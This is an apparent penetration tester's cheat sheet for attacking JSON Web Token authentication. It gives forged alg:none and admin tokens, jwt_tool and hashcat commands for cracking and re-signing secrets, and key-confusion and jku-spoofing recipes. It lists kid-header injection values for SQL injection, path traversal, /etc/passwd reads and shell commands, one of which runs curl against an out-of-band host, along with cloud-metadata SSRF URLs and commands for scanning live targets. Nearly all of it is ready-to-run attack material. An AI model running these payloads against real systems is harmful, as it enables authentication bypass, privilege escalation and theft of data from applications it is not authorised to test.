# Payloads & Cheatsheet

Copy-paste tokens and command recipes, organized by goal. Real, decodable tokens; swap
claim values for your own test-user markers. jwt_tool lives at `/home/ram/jwt_tool`
(config + keys in `/home/ram/.jwt_tool`). Legend: `‹…›` placeholder · `⚑` · `★`.

> All tokens below decode cleanly. Alias once: `alias jtool='python3 /home/ram/jwt_tool/jwt_tool.py'`.

---

## 0. Decode / inspect

```bash
jtool ‹JWT›                                   # decode header+payload, run quick checks
jtool ‹JWT› -v                                # verbose
echo 'eyJhbGci...' | tr '_-' '/+' | base64 -d # manual base64url decode (re-pad as needed)
```
Reference sample token (HS256, secret `secret`, `{"login":"ticarpi"}`):
```
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJsb2dpbiI6InRpY2FycGkifQ.bsSwqj2c2uI9n7-ajmi3ixVGhPUiY7jO9SUn9dm15Po
```

---

## 1. alg:none family (forge with no key)

```
# {"alg":"none"}  {"sub":"1234","name":"user","role":"user"}   (empty signature)
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciJ9.

# {"alg":"None"}  role:admin
eyJhbGciOiJOb25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.

# {"alg":"nOnE"}  role:admin
eyJhbGciOiJuT25FIiwidHlwIjoiSldUIn0.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.
```
```bash
jtool ‹JWT› -X a        # auto-generate all alg:none case variants
```

---

## 2. HMAC secret — crack then re-sign

```bash
# crack (hashcat, fastest):
hashcat -a 0 -m 16500 token.jwt /usr/share/wordlists/rockyou.txt
hashcat -a 0 -m 16500 token.jwt jwt.secrets.list -r /usr/share/hashcat/rules/best64.rule

# crack (jwt_tool):
jtool ‹JWT› -C -d /usr/share/wordlists/rockyou.txt
jtool ‹JWT› -C -p "secret"

# re-sign after cracking:
jtool ‹JWT› -T -S hs256 -k "‹found-secret›"
```
Known-secret pair (secret = `secret`); crack the first, mint the second:
```
user : eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoidXNlciJ9.9I_L-_8fYyJ6RywbB8KDilRfnrZizqFePrJVSjK-T0g
admin: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0IiwibmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.UzdVfK4PGmjnfByxJr93GxMTrAro4GSUUge3K-0hKls
```

Empty-secret token (`{"login":"admin"}`, HS256 with `""`):
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJsb2dpbiI6ImFkbWluIn0.nMT8J7Y7BK41v0qM-_8RwV6yvpG9yzigLrcHvZZ131c
```

---

## 3. HS/RS algorithm confusion

```bash
# 1. get the public key (JWKS or cert); if not published, derive it:
docker run --rm -it portswigger/sig2n ‹token1› ‹token2›       # candidate PEMs + forged tokens
#   extract RSA pubkey from a TLS cert:
openssl s_client -connect ‹host›:443 2>/dev/null </dev/null | openssl x509 -pubkey -noout > public.pem
#   or from a JWKS 'n'/'e' (Burp JWT Editor "New RSA Key" → PEM)

# 2. forge: sign HS256 with the public key bytes as the HMAC secret:
jtool ‹JWT› -X k -pk public.pem
jtool ‹JWT› -T -S hs256 -k "$(cat public.pem)"                 # manual variant

# 3. manual HMAC (full byte control):
printf '%s' "$H_B64.$P_B64" | openssl dgst -sha256 -mac HMAC \
  -macopt "hexkey:$(xxd -p public.pem | tr -d '\n')" -binary | basenc --base64url | tr -d '='
```
⚑ Try the PEM, the base64(PEM), and the DER form as the secret — libs differ (`03` §C4).

---

## 4. kid header attacks

```bash
# path traversal → /dev/null (empty key), sign HS256 with empty secret:
jtool ‹JWT› -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
```
Ready token (`kid=../../../../../../dev/null`, HS256 empty key, `{"sub":"1234","role":"admin"}`):
```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6Ii4uLy4uLy4uLy4uLy4uLy4uL2Rldi9udWxsIn0.eyJzdWIiOiIxMjM0Iiwicm9sZSI6ImFkbWluIn0.EX3XpDYQ1s6kGmmswKZhm-fSyDH76p3t55KcQ1VpVM4
```
```
# kid key-source injections (set via -hc kid -hv '<payload>'):
../../../../../../proc/sys/kernel/randomize_va_space      # key = "2" / "2\n"
0' UNION SELECT 'attacker-known-secret'-- -               # SQLi → sign with that secret
x|whoami            x; cat /etc/passwd #        $(id)      # command injection
../../../../etc/passwd        /proc/self/environ          # LFI / file read
x; curl http://‹ID›.oast.site                             # blind cmdi → OAST
```

---

## 5. jku / x5u — host your JWKS

```bash
# spoof JWKS via jku (jwt_tool hosts/points automatically with -ju or jwtconf.ini):
jtool ‹JWT› -X s -ju https://‹YOUR-HOST›/jwks.json
```
```
# jku allowlist-bypass values:
https://trusted.example.com@‹YOUR-HOST›/jwks.json
https://‹YOUR-HOST›/trusted.example.com/jwks.json
https://‹YOUR-HOST›/jwks.json#trusted.example.com
https://trusted.example.com.‹YOUR-HOST›/jwks.json
# jku SSRF:
http://169.254.169.254/latest/meta-data/        http://‹ID›.oast.site/
```

---

## 6. Embedded jwk / x5c (self-signed, no hosting)

```bash
jtool ‹JWT› -X i -I -pc role -pv admin           # inject inline JWKS (CVE-2018-0114) + tamper
# self-signed cert for x5c:
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 1 -nodes -subj "/CN=x"
openssl x509 -in cert.pem -outform DER | base64 -w0     # → x5c:[ "<this>" ]
```

---

## 7. Claim tampering (needs a forging primitive or unverified sig)

```bash
jtool ‹JWT› -I -pc role -pv admin -S hs256 -k "‹secret-or-pubkey›"     # set role=admin
jtool ‹JWT› -I -pc sub  -pv "victim@corp.test" -S hs256 -k "‹secret›"  # impersonate
jtool ‹JWT› -T                                                         # interactive: edit any claim/timestamp
```
High-value claim swaps:
```json
{"role":"admin"}  {"isAdmin":true}  {"roles":["admin"]}  {"scope":"openid profile admin"}
{"sub":"1"}  {"user_id":1337}  {"tenant":"victim"}  {"exp":9999999999}  {"aud":"https://api.corp"}
```

---

## 8. CVE exploit shortcuts (jwt_tool -X)

```bash
jtool ‹JWT› -X a    # alg:none                      (CVE-2015-2951)
jtool ‹JWT› -X k -pk public.pem   # key confusion    (CVE-2016-10555)
jtool ‹JWT› -X i    # inject inline JWKS             (CVE-2018-0114)
jtool ‹JWT› -X b    # blank password                 (CVE-2019-20933 / CVE-2020-28637)
jtool ‹JWT› -X n    # null signature                 (CVE-2020-28042)
jtool ‹JWT› -X p    # psychic signature (ES256 r=s=0)(CVE-2022-21449)
jtool ‹JWT› -X s -ju ‹URL›   # spoof JWKS (jku)
```

---

## 9. Live-target scanning (send forged tokens straight to the app)

```bash
# from a saved raw HTTP request (auto-populates headers/cookies/POST — recommended):
jtool -t https://‹target›/ -r request.txt -M at

# with explicit cookie/header + success canary:
jtool -t https://‹target›/ -rc "jwt=‹JWT›;other=x" -rh "Origin: null" -cv "Welcome" -M pb

# fuzz a header claim with a wordlist (e.g. kid SQLi/LFI vectors):
jtool -t https://‹target›/ -rc "jwt=‹JWT›" -I -hc kid -hv kid_vectors.txt
```
Modes: `-M pb` playbook audit · `-M er` fuzz existing claims for errors · `-M cc` fuzz
common claims · `-M at` all tests. Query a logged request: `jtool -Q jwttool_‹id›`.

---

## 10. Wordlists & resources

- HMAC secrets: [wallarm/jwt-secrets](https://github.com/wallarm/jwt-secrets)
  (`jwt.secrets.list`), rockyou, SecLists.
- kid/LFI vectors: SecLists `Fuzzing/LFI`, the app's own static file paths.
- JWKS endpoint list: jwt_tool `jwks-common.txt`
  (`/.well-known/jwks.json`, `/jwks.json`, `/oauth2/v1/keys`, …).
- Payload collections: [PayloadsAllTheThings — JSON Web Token](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/JSON%20Web%20Token),
  [HackTricks — Hacking JWT](https://book.hacktricks.wiki/en/pentesting-web/hacking-jwt-json-web-tokens.html).
